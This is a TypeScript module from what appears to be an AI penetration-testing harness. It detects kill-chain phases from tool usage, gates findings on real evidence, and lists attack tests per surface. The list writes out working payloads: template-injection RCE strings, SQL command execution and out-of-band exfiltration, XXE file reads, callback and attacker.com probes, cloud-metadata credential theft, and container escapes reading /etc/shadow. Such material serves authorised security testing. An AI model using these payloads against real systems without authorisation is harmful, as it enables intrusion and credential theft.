/**
 * Offensive phase detection, transition directives, counter-logic vectors,
 * and the Counter-Logic Gauntlet (permanent adversarial reasoning protocol).
 *
 * Three layers work together:
 *
 * 1. **Phase detection & transitions** — inferred from tool usage, not
 *    self-report.  Mandatory directives push the model through the kill chain.
 *
 * 2. **Surface vectors** — concrete attack test suggestions matched to
 *    surface labels (auth, payment, JS, traffic, etc.).  Pillar 2 of the
 *    Counter-Logic Protocol.
 *
 * 3. **The Gauntlet** — a permanent cognitive protocol (all 4 pillars +
 *    the 4-step ritual + quick reference checklist) injected every turn to
 *    force the model to challenge its own assumptions, invert its reasoning,
 *    adopt adversarial personas, trace blast radius, and prescribe hardening.
 *    This is NOT conditional — it fires on every single turn.
 */

// ---------------------------------------------------------------------------
// Phase definitions
// ---------------------------------------------------------------------------

export const OFFENSIVE_PHASES = [
  "recon",
  "enumerate",
  "exploit",
  "post-exploit",
  "report",
] as const;

export type OffensivePhase = (typeof OFFENSIVE_PHASES)[number];

// Tools the model uses in each phase — used to classify, not to restrict.
const RECON_TOOLS = new Set([
  "nmap", "masscan", "httpx", "dnsx", "subfinder", "amass",
  "whatweb", "wafw00f", "dig", "whois", "shodan", "censys",
  "theHarvester", "assetfinder", "bbot",
  "fingerprintx", "tlsx", "naabu", "rustscan",
  "gau", "waymore", "baddns", "aardwolf", "ardpscan",
  "sshamble", "testssl", "testssl.sh",
]);

const ENUMERATE_TOOLS = new Set([
  "gobuster", "feroxbuster", "dirsearch", "ffuf", "wfuzz",
  "nikto", "arjun", "paramspider", "katana", "hakrawler",
  "source-deep", "linkfinder", "jsluice", "secretfinder",
  "jsa", "retire", "webpack-analyzer",
  "mitmproxy", "burp", "zap", "cariddi",
  "cyber_source", "cyber_entity",
  "wpscan", "graphql-cop", "kiterunner", "kr",
  "enum4linux-ng", "ldapdomaindump", "rpcclient", "smbclient",
  "snmpwalk", "onesixtyone", "jadx", "apktool", "frida-tools",
  "trivy", "gitleaks", "trufflehog", "kingfisher", "semgrep",
  "prowler", "crane", "aws", "az", "binwalk", "exiftool",
  "steghide", "foremost",
]);

export const EXPLOIT_TOOLS_SET = new Set([
  "sqlmap", "dalfox", "commix", "tplmap", "ssrfmap",
  "nuclei", "xsstrike", "nosqlmap", "ysoserial",
  "hydra", "john", "hashcat", "responder", "impacket",
  "metasploit", "msfvenom", "searchsploit",
  "netexec", "nxc", "certipy", "certipy-ad", "bloodyad",
  "coercer", "mitm6", "krbrelayx", "ntlmrelayx", "kerbrute",
  "phpggc", "smuggler", "interactsh-client", "jwt_tool",
  "frida", "objection", "garak", "promptfoo", "poc-script",
  "pacu", "hcxdumptool",
  "impacket-ntlmrelayx", "impacket-getST", "impacket-GetNPUsers",
  "impacket-GetUserSPNs", "impacket-rbcd", "impacket-mssqlclient",
]);

const EXPLOIT_TOOLS = EXPLOIT_TOOLS_SET;

const POST_EXPLOIT_TOOLS = new Set([
  "mimikatz", "rubeus", "bloodhound", "bloodhound-python", "sharphound",
  "crackmapexec", "evil-winrm", "psexec", "wmiexec",
  "linpeas", "winpeas", "pspy",
  "chisel", "ligolo", "ligolo-ng", "sliver", "sliver-client",
  "kubectl", "proxychains", "proxychains4", "socat",
  "impacket-secretsdump", "impacket-psexec", "impacket-wmiexec", "impacket-smbexec",
]);

const REPORT_TOOLS = new Set([
  "cyber_report", "cyber_verification", "cyber_capitalise", "cyber_cleanup",
  "harness:verification", "rapports-cyber", "capitaliser-cyber",
]);

// ---------------------------------------------------------------------------
// Phase detection — data-driven, not model-declared
// ---------------------------------------------------------------------------

export interface PhaseInput {
  toolsUsed: readonly string[];
  recentTools?: readonly string[];
  observationCount: number;
  surfacesTotal: number;
  surfacesTested: number;
  surfacesUntested: number;
  surfacesInProgress: number;
  confirmedFindings: number;
  consecutiveExploitFailures: number;
}

export function classifyToolPhase(tool: string): OffensivePhase | null {
  const name = String(tool ?? "").trim();
  if (!name) return null;
  if (REPORT_TOOLS.has(name)) return "report";
  if (POST_EXPLOIT_TOOLS.has(name)) return "post-exploit";
  if (EXPLOIT_TOOLS.has(name)) return "exploit";
  if (ENUMERATE_TOOLS.has(name)) return "enumerate";
  if (RECON_TOOLS.has(name)) return "recon";
  if (/^impacket-[a-z0-9_-]+$/i.test(name)) return "exploit";
  if (/(?:^|__)maltego(?:__|[._])/i.test(name)) return "recon";
  if (/(?:^|__)burpsuite(?:__|[._])(?:sitemap|scope|spider)/i.test(name)) return "recon";
  if (
    /(?:^|__)burpsuite(?:__|[._])(?:repeater|intruder|start_scan|collaborator|scanner|burp_send_to_repeater|burp_send_to_intruder)/i.test(
      name,
    )
  )
    return "exploit";
  if (
    /(?:^|__)(?:burpsuite|chrome-devtools|playwright|rea|ghidra|craft-anything|cloudflare)(?:__|[._])/i.test(
      name,
    )
  )
    return "enumerate";
  if (
    /(?:^|__)ssh-mcp(?:__|[._])/i.test(name) ||
    /^ssh_(?:exec|tunnel|sftp|session|job|network|server)$/i.test(name)
  )
    return "post-exploit";
  return null;
}

export function isExploitTool(tool: string): boolean {
  const name = String(tool ?? "").trim();
  return EXPLOIT_TOOLS_SET.has(name) || classifyToolPhase(name) === "exploit";
}

// The target a finding operates on, read from its reproduction evidence and
// never from the tool used, so the rule cannot be satisfied by its own premise.
const RE_TARGET_RE =
  /\b(?:elf(?:[\s-]?(?:32|64))?|mach-?o|pe32\+?|portable executable|disassembl|decompil|dex|smali)\b|\.(?:so|dll|dylib|apk|aab|ipa|exe|bin|o|ko|elf|class)\b/i;
const WEB_TARGET_RE = /\bhttps?:\/\//i;

// Evidence that stands behind a reverse-engineering claim: a disassembler,
// decompiler, debugger or mobile unpacker — raw shell is not enough.
function isReverseEngineeringTool(tool: string): boolean {
  const name = String(tool ?? "").trim().toLowerCase();
  if (/(?:^|__)(?:ghidra|rea)(?:__|[._])/i.test(name)) return true;
  return /^(?:r2|radare2|rabin2|objdump|readelf|nm|strings|gdb|lldb|jadx|apktool|frida|frida-tools|dex2jar|ltrace|strace)$/i.test(
    name,
  );
}

// Evidence that stands behind a web claim: an intercepting proxy, a browser
// driver, or an HTTP client — curl and raw shell HTTP are accepted, the point
// is that some HTTP evidence exists.
export function isWebEvidenceTool(tool: string, input: string): boolean {
  const name = String(tool ?? "")
    .trim()
    .toLowerCase();
  if (/(?:^|__)(?:burpsuite|playwright|chrome-devtools)(?:__|[._])/i.test(name))
    return true;
  if (
    /^(?:curl|httpx|wget|nuclei|ffuf|wfuzz|gobuster|feroxbuster|nikto|sqlmap)$/i.test(
      name,
    )
  )
    return true;
  return (
    /\b(?:curl|wget|openssl\s+s_client|nc)\b/i.test(input) &&
    WEB_TARGET_RE.test(input)
  );
}

export interface FindingEvidenceObservation {
  tool: string;
  input: string;
  output: string;
  success: boolean;
}

/**
 * The refusal reason when a finding's domain needs a specialised tool and none
 * of its successful reproduction observations used one; null when the domain is
 * not one the gate covers, so an unclassified finding is never blocked. The
 * domain is read from the target in the evidence, never from the tool used.
 */
export function findingToolGateReason(
  reproduction: readonly FindingEvidenceObservation[],
): string | null {
  const ok = reproduction.filter((o) => o.success);
  if (!ok.length) return null;
  const blob = ok.map((o) => `${o.input}\n${o.output}`).join("\n");
  if (RE_TARGET_RE.test(blob)) {
    return ok.some((o) => isReverseEngineeringTool(o.tool))
      ? null
      : "A reverse-engineering finding on a binary target must cite evidence from a disassembler, decompiler or debugger (e.g. ghidra/rea, objdump, gdb, jadx), not only raw shell.";
  }
  if (WEB_TARGET_RE.test(blob)) {
    return ok.some((o) => isWebEvidenceTool(o.tool, o.input))
      ? null
      : "A web finding against an http(s) target must cite HTTP evidence (an intercepting proxy, a browser driver, or an HTTP client such as curl), not only unrelated shell output.";
  }
  return null;
}

// A reference names a CVE; a proof exercises it. This separates the two.
const CVE_RE = /\bCVE-\d{4}-\d{3,7}\b/i;

// Desk-work tools: they look a CVE up, read an advisory or a PoC, search the
// web — none of them touch the target. A CVE claim that rests only on these is
// a version guess, not a verified vulnerability.
function isCveLookupOnlyTool(tool: string): boolean {
  const name = String(tool ?? "")
    .trim()
    .toLowerCase();
  if (/(?:^|__)(?:cyber_cve|cve_cli|searchsploit|websearch|webfetch)(?:__|[._]|$)/i.test(name))
    return true;
  return /^(?:cyber_cve|cve_cli|searchsploit|websearch|websearch_cli|webfetch|read|write|edit|grep|glob|ls|cat|exa)$/i.test(
    name,
  );
}

/**
 * The refusal reason when a finding asserts a CVE but no successful
 * reproduction observation actually exercised the target — every proof is a
 * lookup, a version banner or an advisory read. A verified vulnerability needs
 * a reproduction that ran against the target (a PoC/exploit/scanner probe), not
 * a desk match. Null when the claim names no CVE, so other findings pass
 * untouched; also null once at least one non-lookup reproduction exists.
 */
export function findingCveGateReason(
  claim: string,
  reproduction: readonly FindingEvidenceObservation[],
): string | null {
  if (!CVE_RE.test(String(claim ?? ""))) return null;
  const ok = reproduction.filter((o) => o.success);
  const exercisedTarget = ok.some((o) => !isCveLookupOnlyTool(o.tool));
  if (exercisedTarget) return null;
  return "A finding that asserts a CVE must cite a reproduction that exercised the target (a PoC, exploit or active scanner probe), not only a CVE lookup, version banner or advisory read. Verify it on the target before claiming it, or lower the claim to a suspected/version-based observation.";
}

export function detectPhase(input: PhaseInput): OffensivePhase {
  const tools = new Set(input.toolsUsed);
  let reconCount = 0;
  let enumCount = 0;
  let exploitCount = 0;
  let postCount = 0;
  let reportCount = 0;
  for (const t of tools) {
    const phase = classifyToolPhase(t);
    if (phase === "recon") reconCount += 1;
    else if (phase === "enumerate") enumCount += 1;
    else if (phase === "exploit") exploitCount += 1;
    else if (phase === "post-exploit") postCount += 1;
    else if (phase === "report") reportCount += 1;
  }

  // 3-failure backtrack: forced return to enumerate
  if (input.consecutiveExploitFailures >= 3) return "enumerate";

  // Report: reporting/verification tools active
  if (reportCount > 0) return "report";

  // Post-exploit: confirmed findings and post-exploit tools active
  if (input.confirmedFindings > 0 && postCount > 0) return "post-exploit";

  // Recent-window activity overrides set-cardinality lock-in when chronological
  // tool calls are provided: repeated exploit calls after broad recon enter exploit,
  // while sustained enumeration after old exploit calls returns to enumerate.
  if (Array.isArray(input.recentTools) && input.recentTools.length > 0) {
    const classifiedTail = input.recentTools
      .map((t) => classifyToolPhase(t))
      .filter((p): p is OffensivePhase => p !== null)
      .slice(-8);
    let recentRecon = 0;
    let recentEnum = 0;
    let recentExploit = 0;
    for (const p of classifiedTail) {
      if (p === "recon") recentRecon += 1;
      else if (p === "enumerate") recentEnum += 1;
      else if (p === "exploit") recentExploit += 1;
    }
    if (recentEnum > recentExploit && recentEnum >= recentRecon) {
      return "enumerate";
    }
    if (
      (recentExploit >= 2 && recentExploit >= recentEnum) ||
      (recentExploit > 0 && recentExploit >= recentRecon && recentExploit >= recentEnum)
    ) {
      return "exploit";
    }
  }

  // Exploit: exploit tools are the dominant activity
  if (exploitCount > 0 && exploitCount >= reconCount) return "exploit";

  // Enumerate: enumeration tools in use, or surfaces declared and being mapped
  if (enumCount > 0 || (input.surfacesTotal > 0 && input.surfacesInProgress > 0))
    return "enumerate";

  // Report: all declared surfaces tested with no pending/in-progress surfaces
  if (
    input.surfacesTotal > 0 &&
    input.surfacesTested >= input.surfacesTotal &&
    input.surfacesUntested === 0 &&
    input.surfacesInProgress === 0
  )
    return "report";

  // Default: recon
  return "recon";
}

// ---------------------------------------------------------------------------
// Transition readiness — when should the model move to the next phase?
// ---------------------------------------------------------------------------

interface TransitionCheck {
  ready: boolean;
  targetPhase: OffensivePhase;
  reason: string;
}

export function transitionCheck(
  currentPhase: OffensivePhase,
  input: PhaseInput,
): TransitionCheck | null {
  if (currentPhase === "recon") {
    // Recon → enumerate: surfaces declared OR enough passive observations
    if (input.surfacesTotal > 0 || input.observationCount >= 8) {
      return {
        ready: true,
        targetPhase: "enumerate",
        reason: input.surfacesTotal > 0
          ? `${input.surfacesTotal} surface(s) identified. Start active enumeration: map parameters, endpoints, and input vectors on each surface.`
          : `${input.observationCount} observations collected without declaring surfaces. Name the attack surfaces before continuing.`,
      };
    }
  }

  if (currentPhase === "enumerate") {
    // Enumerate → exploit: surfaces declared AND at least some have parameters/endpoints mapped
    if (input.surfacesTotal > 0 && input.observationCount >= 12 && input.surfacesUntested > 0) {
      return {
        ready: true,
        targetPhase: "exploit",
        reason: `Enumeration sufficient: ${input.surfacesTotal} surfaces, ${input.observationCount} observations. ${input.surfacesUntested} surface(s) await offensive testing.`,
      };
    }
  }

  if (currentPhase === "exploit") {
    // Exploit → post-exploit: at least one confirmed finding
    if (input.confirmedFindings > 0 && input.surfacesUntested === 0) {
      return {
        ready: true,
        targetPhase: "post-exploit",
        reason: `${input.confirmedFindings} confirmed finding(s), all surfaces tested. Deepen: escalate confirmed findings, look for chains, test lateral impact.`,
      };
    }
    // Exploit → enumerate (backtrack): 3 consecutive failures
    if (input.consecutiveExploitFailures >= 3) {
      return {
        ready: true,
        targetPhase: "enumerate",
        reason: `3 consecutive exploit failures. Backtrack to enumeration: gather more information before retrying. Different tool, different angle.`,
      };
    }
  }

  if (currentPhase === "post-exploit") {
    if (
      input.surfacesTotal > 0 &&
      input.surfacesTested >= input.surfacesTotal &&
      input.surfacesUntested === 0 &&
      input.surfacesInProgress === 0
    ) {
      return {
        ready: true,
        targetPhase: "report",
        reason: `All ${input.surfacesTotal} surface(s) tested and post-exploitation complete. Transition to reporting: verify every finding with independent controls.`,
      };
    }
  }

  return null;
}

// ---------------------------------------------------------------------------
// Counter-logic vectors — concrete attack suggestions per surface
// ---------------------------------------------------------------------------

/** A counter-logic vector applicable to a surface. */
export interface CounterLogicVector {
  pillar: 1 | 2 | 3 | 4;
  category: string;
  test: string;
}

/**
 * Keywords in a surface label that suggest specific counter-logic vectors.
 *
 * Each pattern maps label content to Pillar 2/3 attack vectors.  The vectors
 * are concrete enough that a model can act on them without loading a skill.
 */
const SURFACE_VECTORS: {
  pattern: RegExp;
  vectors: CounterLogicVector[];
}[] = [
  {
    pattern: /auth|login|session|token|jwt|oauth|sso|saml/i,
    vectors: [
      { pillar: 2, category: "State-Machine Skip", test: "Access protected endpoints without completing the auth flow (forced browsing)" },
      { pillar: 2, category: "IDOR", test: "Replace your user/session ID with another user's in the same request" },
      { pillar: 2, category: "Race Condition", test: "Send parallel login/token-refresh requests — does it issue duplicate sessions?" },
      { pillar: 1, category: "Inversion", test: "What happens with an expired token? A malformed token? An empty Authorization header?" },
    ],
  },
  {
    pattern: /pay|checkout|cart|order|price|amount|balance|money.?transfer|bank.?transfer|wallet|credit|debit|invoice/i,
    vectors: [
      { pillar: 2, category: "Parameter Tampering", test: "Set quantity to -1 or 0, price to 0.001, amount to negative — does the server validate?" },
      { pillar: 2, category: "Race Condition (TOCTOU)", test: "Send 10 concurrent transfer/payment requests — does it debit once or ten times?" },
      { pillar: 2, category: "State-Machine Skip", test: "Call confirm/complete without passing through validate/payment step" },
      { pillar: 2, category: "Callback Forgery", test: "Forge the payment webhook — does the server verify the signature or trust the client?" },
      { pillar: 4, category: "Precision Truncation", test: "Transfer 0.001 units repeatedly — do rounding errors accumulate?" },
    ],
  },
  {
    pattern: /api|endpoint|rest|graphql|grpc/i,
    vectors: [
      { pillar: 2, category: "IDOR Nested", test: "GET /tenant/A/resource/999 — does it verify resource 999 belongs to tenant A?" },
      { pillar: 2, category: "Method Tampering", test: "Replace GET with PUT/DELETE/PATCH — does the server enforce method restrictions?" },
      { pillar: 1, category: "Inversion", test: "What is assumed never null in the response? Send requests that break that assumption." },
      { pillar: 2, category: "Mass Assignment", test: "Add extra fields (role, isAdmin, status) to POST/PATCH — does the server accept them?" },
    ],
  },
  {
    pattern: /upload|file|image|document|attachment|media/i,
    vectors: [
      { pillar: 2, category: "File Upload Bypass", test: "Upload .php/.jsp/.aspx with double extension, null byte, or MIME mismatch" },
      { pillar: 1, category: "Inversion", test: "Upload a 0-byte file, a 100MB file, a file with path traversal in the name (../../etc/passwd)" },
      { pillar: 2, category: "Race Condition", test: "Upload + access the file before server-side validation/virus scan completes" },
    ],
  },
  {
    pattern: /search|query|filter|sort|param/i,
    vectors: [
      { pillar: 2, category: "Injection", test: "SQL injection in search/filter params: ' OR 1=1--, UNION SELECT, blind time-based" },
      { pillar: 2, category: "SSTI", test: "Template injection in search output: {{7*7}}, ${7*7}, #{7*7}" },
      { pillar: 1, category: "Inversion", test: "Empty search, search with 10000 chars, search with null bytes — observe error handling" },
    ],
  },
  {
    pattern: /admin|dashboard|panel|manage|config|setting/i,
    vectors: [
      { pillar: 2, category: "Privilege Escalation", test: "Access admin endpoints with a regular user token — is authorization enforced per-endpoint?" },
      { pillar: 2, category: "State-Machine Skip", test: "Call admin actions (delete user, change config) without the approval/confirmation step" },
      { pillar: 1, category: "Inversion", test: "What happens if the admin role is removed mid-session? Does the session retain privileges?" },
    ],
  },
  {
    pattern: /register|signup|account|profile|user/i,
    vectors: [
      { pillar: 2, category: "Race Condition", test: "Create the same account concurrently — does uniqueness hold under parallel requests?" },
      { pillar: 2, category: "Mass Assignment", test: "Add role=admin or verified=true to the registration payload" },
      { pillar: 2, category: "IDOR", test: "View/edit another user's profile by changing the user ID in the URL/body" },
    ],
  },
  {
    pattern: /coupon|discount|promo|voucher|referral|reward/i,
    vectors: [
      { pillar: 2, category: "Race Condition", test: "Apply the same one-time coupon concurrently — does it apply twice?" },
      { pillar: 2, category: "Parameter Tampering", test: "Negative discount amount, coupon on zero-value cart, stacking incompatible coupons" },
      { pillar: 4, category: "Cobra Effect", test: "Create referral loop (A refers B, B refers A) — does it grant infinite rewards?" },
    ],
  },
  {
    pattern: /mobile|app|flutter|android|ios|apk/i,
    vectors: [
      { pillar: 3, category: "Clock Manipulation", test: "Does trial/token expiry rely on device time? Change device clock forward/backward." },
      { pillar: 3, category: "Multi-Tap", test: "Tap submit 5x in 100ms — does it spawn 5 backend transactions?" },
      { pillar: 3, category: "Network Flap", test: "Drop network mid-transaction — is the state consistent when reconnected?" },
    ],
  },
  {
    pattern: /websocket|ws|socket|realtime|chat|notification/i,
    vectors: [
      { pillar: 2, category: "CSWSH", test: "Connect from a cross-origin page — is the Origin header validated?" },
      { pillar: 2, category: "Injection", test: "Send malformed JSON/frames — does the server crash or leak errors?" },
      { pillar: 2, category: "Race Condition", test: "Send messages faster than the server processes — does ordering break state?" },
    ],
  },
  {
    pattern: /js|javascript|bundle|chunk|source|spa|react|angular|vue|next|nuxt|webpack|vite|frontend|client.?side/i,
    vectors: [
      { pillar: 2, category: "JS Endpoint Extraction", test: "Download JS bundles/chunks, grep for /api/, /v1/, /graphql, fetch(, axios — map the hidden API surface the UI never exposes" },
      { pillar: 2, category: "Hardcoded Secrets", test: "Search bundles for API keys, tokens, AWS/GCP/Azure credentials, Firebase config, Stripe keys, internal hostnames" },
      { pillar: 2, category: "Source Map Leak", test: "Check for .map files (bundle.js.map) — if present, reconstruct full original source and audit business logic" },
      { pillar: 1, category: "Client-Side Auth", test: "Is authorization enforced only in JS (route guards, role checks in React/Vue)? Bypass by calling the API directly." },
      { pillar: 2, category: "Dead/Debug Code", test: "Search for console.log, debugger, TODO, HACK, staging/dev URLs, feature flags with hardcoded toggles" },
      { pillar: 4, category: "Client Trust", test: "Does the client compute prices, discounts, or permissions locally? Replay the request with tampered values — the server must re-validate." },
    ],
  },
  {
    pattern: /traffic|intercept|proxy|burp|http.?request|http.?response|header.?inject|cookie|cors|csp|hsts|network.?traffic|redirect/i,
    vectors: [
      { pillar: 2, category: "Hidden Endpoints", test: "Capture all traffic during normal usage — find endpoints not in docs: internal APIs, debug routes, health checks, metrics" },
      { pillar: 2, category: "Header Injection", test: "Inject X-Forwarded-For, X-Original-URL, X-Rewrite-URL to bypass IP/path restrictions" },
      { pillar: 2, category: "Cookie Manipulation", test: "Decode session cookies (JWT, base64, serialized objects) — tamper with role/user fields, test without HttpOnly/Secure flags" },
      { pillar: 1, category: "CORS Misconfiguration", test: "Send Origin: https://evil.com — does the server reflect it in Access-Control-Allow-Origin? Test with null origin." },
      { pillar: 2, category: "Redirect Chain Abuse", test: "Follow all 3xx redirects manually — can open redirects chain to steal tokens via Referer or fragment?" },
      { pillar: 4, category: "CSP Bypass", test: "If CSP allows unsafe-inline, script-src with a CDN, or missing frame-ancestors — test XSS/clickjacking through the gap" },
    ],
  },
  // --- XSS ---
  {
    pattern: /xss|cross.?site.?script|reflected|stored|dom.?xss|blind.?xss/i,
    vectors: [
      { pillar: 2, category: "WAF Bypass", test: "Split payload across duplicate parameters, use double-encoding (%253C), fullwidth Unicode, or multipart boundary confusion to bypass WAF" },
      { pillar: 2, category: "Context-Specific Payload", test: "Identify injection context (HTML body, attribute, JS string, template literal, AngularJS) and use the matching escape/payload" },
      { pillar: 2, category: "DOM XSS", test: "Trace location.hash, postMessage, document.referrer to innerHTML/document.write sinks — inject via fragment/message" },
      { pillar: 2, category: "Blind XSS", test: "Inject OOB probe in User-Agent, Referer, contact forms, support tickets, file metadata — wait for admin-context callback" },
      { pillar: 2, category: "SVG/File XSS", test: "Upload SVG with onload=fetch(CALLBACK), or inject XXE payload in SVG to chain XSS+XXE" },
      { pillar: 1, category: "Inversion", test: "If WAF blocks <script>, test <details/open/ontoggle>, <input autofocus onfocus>, <video onloadstart> — alternative tags/events" },
    ],
  },
  // --- SQL Injection ---
  {
    pattern: /sqli|sql.?inject|database|mysql|postgres|mssql|oracle|mariadb|sqlite/i,
    vectors: [
      { pillar: 2, category: "Second-Order SQLi", test: "Register with username admin'-- then trigger password reset or profile export — does the stored input hit an unsafe query later?" },
      { pillar: 2, category: "Stacked Queries RCE", test: "MSSQL: xp_cmdshell + nslookup CALLBACK. PostgreSQL: COPY TO PROGRAM. MySQL: LOAD_FILE/INTO OUTFILE" },
      { pillar: 2, category: "OOB Exfiltration", test: "MSSQL: xp_dirtree to UNC. Oracle: UTL_HTTP.REQUEST. MySQL: LOAD_FILE to DNS — exfiltrate when no visible output" },
      { pillar: 2, category: "NoSQL Injection", test: "MongoDB: replace password with {$gt:''}, inject {$where:'sleep(5000)'}, use [$ne] in query string bracket notation" },
      { pillar: 2, category: "ORM Injection", test: "Sequelize: {$like:'%admin%'} in JSON body. Hibernate: HQL injection via CAST. Prisma: $queryRaw with unsanitized orderBy" },
      { pillar: 1, category: "Inversion", test: "If basic SQLi fails — try different quote types, comment styles (--,--%20,#,;%00), or time-based blind with SLEEP/BENCHMARK" },
    ],
  },
  // --- SSRF ---
  {
    pattern: /ssrf|server.?side.?request|url.?fetch|webhook|pdf.?gen|image.?proxy/i,
    vectors: [
      { pillar: 2, category: "Cloud Metadata", test: "Inject http://169.254.169.254/latest/meta-data/iam/security-credentials/ (AWS), metadata.google.internal (GCP), 169.254.169.254/metadata/identity (Azure)" },
      { pillar: 2, category: "DNS Rebinding", test: "Use a rebinding domain (rbndr.us) that alternates between your IP and 127.0.0.1 with TTL 0 to bypass allowlist-then-fetch" },
      { pillar: 2, category: "Protocol Smuggling", test: "Try gopher:// to send raw TCP to internal Redis/memcached, dict:// for service probing, file:// for local file read" },
      { pillar: 1, category: "Inversion", test: "If direct IPs are blocked — try decimal IP (2130706433), IPv6 (::1), DNS that resolves to 127.0.0.1, URL with @redirect" },
    ],
  },
  // --- SSTI ---
  {
    pattern: /ssti|template.?inject|jinja|twig|freemarker|velocity|pebble|thymeleaf/i,
    vectors: [
      { pillar: 2, category: "Detection Polyglot", test: "Inject <%'${{/#{@}}%>{{ in every reflected input — a 500 or template stack trace confirms template evaluation" },
      { pillar: 2, category: "Engine Identification", test: "{{7*7}} vs ${7*7}: result 49 for {{}} → Jinja2 if {{7*'7'}}=7777777, Twig if 49. ${} → Freemarker if ${'ab'?upper_case}=AB" },
      { pillar: 2, category: "Jinja2 RCE", test: "{{ lipsum.__globals__['os'].popen('id').read() }} or {{ config.__class__.__init__.__globals__['os'].popen('id').read() }}" },
      { pillar: 2, category: "Twig/Freemarker/Velocity RCE", test: "Twig: {{['id']|filter('system')}}. Freemarker: ${'freemarker.template.utility.Execute'?new()('id')}. Velocity: #set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))" },
    ],
  },
  // --- XXE ---
  {
    pattern: /xxe|xml.?external|xml.?inject|xml.?parse|docx.?upload|svg.?upload|xlsx.?parse/i,
    vectors: [
      { pillar: 2, category: "Classic XXE", test: "POST with Content-Type: application/xml, <!ENTITY xxe SYSTEM 'file:///etc/passwd'> — if file contents appear, external entities resolve" },
      { pillar: 2, category: "Blind OOB XXE", test: "Parameter entity loading external DTD that exfiltrates file contents via HTTP callback to your server" },
      { pillar: 2, category: "Office Document XXE", test: "Modify [Content_Types].xml or xl/sharedStrings.xml inside .docx/.xlsx with XXE entity — if callback fires, document parser is vulnerable" },
      { pillar: 2, category: "SVG XXE", test: "Upload SVG with <!ENTITY xxe SYSTEM 'file:///etc/passwd'><text>&xxe;</text> — if file contents render, image processor has XXE" },
    ],
  },
  // --- Deserialization ---
  {
    pattern: /deseriali|serial|pickle|marshal|ysoserial|phar|viewstate|objectinput/i,
    vectors: [
      { pillar: 2, category: "Java Deser", test: "ysoserial CommonsCollections/Spring gadget as Base64 cookie or POST param — DNS callback confirms RCE via deserialization" },
      { pillar: 2, category: "PHP Phar", test: "Submit phar:///tmp/uploaded.jpg as file path — if destruct/wakeup fires, phar deserialization triggers magic methods" },
      { pillar: 2, category: "Python Pickle", test: "Inject cos\\nsystem\\n payload as Base64 session cookie — if callback fires, pickle.loads() on untrusted input" },
      { pillar: 2, category: ".NET TypeNameHandling", test: "JSON body with $type pointing to ObjectDataProvider/Process — if DNS callback fires, Newtonsoft.Json instantiates arbitrary types" },
    ],
  },
  // --- Prototype Pollution ---
  {
    pattern: /prototype.?pollut|__proto__|constructor.?prototype|merge|lodash.?merge|deep.?extend/i,
    vectors: [
      { pillar: 2, category: "JSON Body Pollution", test: "Send {\"__proto__\":{\"isAdmin\":true}} to merge/update endpoint — if subsequent request grants admin, prototype was polluted" },
      { pillar: 2, category: "Query Param Pollution", test: "?constructor[prototype][isAdmin]=true — if behavior changes, query parser populates prototype chain" },
      { pillar: 2, category: "PP2RCE Gadget", test: "Pollute shell/NODE_OPTIONS on a merge endpoint that later calls child_process — DNS callback confirms RCE via pollution" },
    ],
  },
  // --- Cache Poisoning & Request Smuggling ---
  {
    pattern: /cache.?poison|smuggl|desync|cl.te|te.cl|h2\.cl|pipeline|unkeyed/i,
    vectors: [
      { pillar: 2, category: "Unkeyed Header", test: "Add X-Forwarded-Host: attacker.com to a cacheable page — if reflected in cache, visitors get poisoned response" },
      { pillar: 2, category: "CL.TE Desync", test: "POST with CL:6 + TE:chunked, body 0\\r\\n\\r\\nG — if next request gets 405 GPOST, frontend/backend disagree on body boundary" },
      { pillar: 2, category: "H2 Smuggling", test: "HTTP/2 POST with explicit content-length:0 but non-empty body containing a smuggled GET — if admin page returns, H2→H1 downgrade desync" },
      { pillar: 2, category: "Response Queue Poison", test: "Pipeline two requests where the first smuggles a prefix — if you receive another user's response, queue is desynchronized" },
      { pillar: 1, category: "Cache Key Normalization", test: "Request /path vs /Path vs /path/ vs /path;x — if two variants share a cache entry, poison one to serve via the other" },
    ],
  },
  // --- Credential Attacks ---
  {
    pattern: /credential|password|brute.?force|spray|stuff|lockout|mfa|2fa|otp|backup.?code/i,
    vectors: [
      { pillar: 2, category: "Password Spray", test: "1 attempt per account across N accounts, stay at threshold-1 — probe lockout threshold on sacrificial account first" },
      { pillar: 2, category: "Rate Limit Bypass", test: "Rotate X-Forwarded-For, X-Real-IP per request. Try null byte or case-change on username. Use alternate API version/format" },
      { pillar: 2, category: "Username Enumeration", test: "Compare response time, body size, error text between valid and invalid usernames — any consistent delta leaks existence" },
      { pillar: 2, category: "Default Credentials", test: "Tomcat:tomcat/tomcat, Jenkins:admin/admin, Grafana:admin/admin, phpMyAdmin:root/empty, Spring Actuator:no-auth" },
      { pillar: 2, category: "MFA Bypass", test: "Manipulate 2FA response (false→true), reuse OTP code, skip /verify-2fa and go directly to /dashboard, brute-force 4-6 digit code" },
    ],
  },
  // --- Cloud Security ---
  {
    pattern: /cloud|aws|azure|gcp|s3|bucket|iam|lambda|ec2|metadata|imds|serverless/i,
    vectors: [
      { pillar: 2, category: "IMDS v1 SSRF", test: "curl 169.254.169.254/latest/meta-data/iam/security-credentials/ from any SSRF vector — if credentials return, IMDSv2 not enforced" },
      { pillar: 2, category: "S3 Bucket Misconfiguration", test: "aws s3 ls s3://{company}-{backup,dev,assets,logs} --no-sign-request — if listing or read succeeds, bucket is public" },
      { pillar: 2, category: "IAM Privilege Escalation", test: "Check for iam:PassRole + lambda:CreateFunction or ec2:RunInstances — create resource that assumes higher-privilege role" },
      { pillar: 2, category: "Lambda Env Leakage", test: "aws lambda get-function — if Environment.Variables contains DB creds/API keys in plaintext, secrets leak to any GetFunction principal" },
      { pillar: 2, category: "Cross-Account Trust", test: "Inspect AssumeRolePolicyDocument for Principal:* or missing sts:ExternalId condition — assume-role from your account" },
      { pillar: 2, category: "Azure IMDS Token", test: "curl -H 'Metadata:true' 169.254.169.254/metadata/identity/oauth2/token — if access_token returns, managed identity is reachable" },
    ],
  },
  // --- Container Security ---
  {
    pattern: /container|docker|kubernetes|k8s|pod|kubelet|etcd|helm|registry|cgroup/i,
    vectors: [
      { pillar: 2, category: "Docker Socket Escape", test: "ls -la /var/run/docker.sock — if writable, spawn privileged container mounting host root and read /etc/shadow" },
      { pillar: 2, category: "K8s Service Account Abuse", test: "cat /var/run/secrets/kubernetes.io/serviceaccount/token + query kubernetes.default.svc — if secrets list, RBAC misconfigured" },
      { pillar: 2, category: "Exposed Kubelet", test: "curl -sk https://{node}:10250/pods — if pod listing returns without auth, kubelet is unauthenticated → RCE on pods via /run" },
